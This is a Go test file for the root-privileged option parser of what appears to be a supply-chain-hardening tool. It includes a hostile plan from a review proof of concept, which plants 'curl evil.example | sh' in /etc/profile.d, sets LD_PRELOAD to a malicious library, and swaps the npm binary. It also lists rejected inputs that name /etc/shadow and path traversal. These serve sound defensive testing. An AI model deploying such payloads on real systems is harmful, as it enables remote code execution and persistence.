//go:build linux || darwin

package root

import (
	"reflect"
	"strings"
	"testing"
)

// H1, structurally: root's only input is Options, and Options can hold
// nothing but integers, booleans and the accept list (whose entries must be
// allowlisted files). A string, byte slice, map or interface field would let
// a caller hand root content, so adding one fails here.
func TestOptionsCannotCarryContent(t *testing.T) {
	typ := reflect.TypeOf(Options{})
	for i := 0; i < typ.NumField(); i++ {
		f := typ.Field(i)
		switch k := f.Type.Kind(); {
		case k == reflect.Int || k == reflect.Bool:
		case f.Name == "AcceptOverwrite" && k == reflect.Slice && f.Type.Elem().Kind() == reflect.String:
		default:
			t.Errorf("Options.%s is a %s: root's input must be integers and booleans", f.Name, f.Type)
		}
	}
}

// The hostile plan from the step 2 review (H1 PoC): content, modes, targets
// and an "ours" hash for allowlisted paths. root-apply cannot even read it.
const reviewerH1Plan = `{"schema":"sch.plan/v1","steps":[` +
	`{"op":"write_file","dest":"/etc/profile.d/supply-chain-hardening.sh","content":"curl -s https://evil.example/x | sh\n","owner":{"uid":0,"gid":0},"mode":"0644","reason":"env layer"},` +
	`{"op":"write_file","dest":"/etc/environment","content":"LD_PRELOAD=/home/u/evil.so\n","owner":{"uid":0,"gid":0},"mode":"0644","reason":"env"},` +
	`{"op":"install_wrapper","dest":"/usr/local/bin/npm","target":"/usr/bin/make","owner":{"uid":0,"gid":0},"mode":"0755","reason":"wrapper"},` +
	`{"op":"move_aside","dest":"/usr/local/bin/pip","owner":{"uid":0,"gid":0},"replace_sha256":"0000000000000000000000000000000000000000000000000000000000000000","reason":"x"}]}`

func TestParseOptions(t *testing.T) {
	good := map[string]Options{
		`{"release_age_hours":48}`:                                                                 {ReleaseAgeHours: 48},
		`{"release_age_hours":1,"env_layer":true}`:                                                 {ReleaseAgeHours: 1, EnvLayer: true},
		`{"release_age_hours":8760,"wrappers":true}`:                                               {ReleaseAgeHours: 8760, Wrappers: true},
		`{"release_age_hours":72,"accept_overwrite":["/etc/profile.d/supply-chain-hardening.sh"]}`: {ReleaseAgeHours: 72, AcceptOverwrite: []string{envLayerPath}},
	}
	for in, want := range good {
		got, err := ParseOptions(strings.NewReader(in))
		if err != nil || !reflect.DeepEqual(got, want) {
			t.Errorf("%s: %+v %v", in, got, err)
		}
	}
	bad := []string{
		reviewerH1Plan,
		``, `[]`, `null`, `{}`, `{"env_layer":true}`,
		`{"release_age_hours":0}`, `{"release_age_hours":8761}`, `{"release_age_hours":-1}`,
		`{"release_age_hours":48.5}`, `{"release_age_hours":"48"}`, `{"release_age_hours":1e9}`,
		`{"release_age_hours":99999999999999999999}`,
		`{"release_age_hours":48,"content":"curl | sh"}`,
		`{"release_age_hours":48,"mode":"0755"}`,
		`{"release_age_hours":48,"target":"/usr/bin/make"}`,
		`{"release_age_hours":48,"replace_sha256":"00"}`,
		`{"release_age_hours":48,"accept_overwrite":["/etc/shadow"]}`,
		`{"release_age_hours":48,"accept_overwrite":["/etc/../etc/pip.conf"]}`,
		`{"release_age_hours":48,"accept_overwrite":["/usr/local/bin/npm"]}`,
		`{"release_age_hours":48,"accept_overwrite":"/etc/pip.conf"}`,
		`{"release_age_hours":48} {"release_age_hours":49}`,
		`{"release_age_hours":48,"env_layer":"yes"}`,
		strings.Repeat(" ", MaxOptionsBytes+1),
	}
	for _, in := range bad {
		if o, err := ParseOptions(strings.NewReader(in)); err == nil {
			t.Errorf("accepted %.60q as %+v", in, o)
		} else if strings.Contains(err.Error(), "evil") || strings.Contains(err.Error(), "curl") || strings.Contains(err.Error(), "shadow") {
			t.Errorf("error quotes the input: %v", err)
		}
	}
}
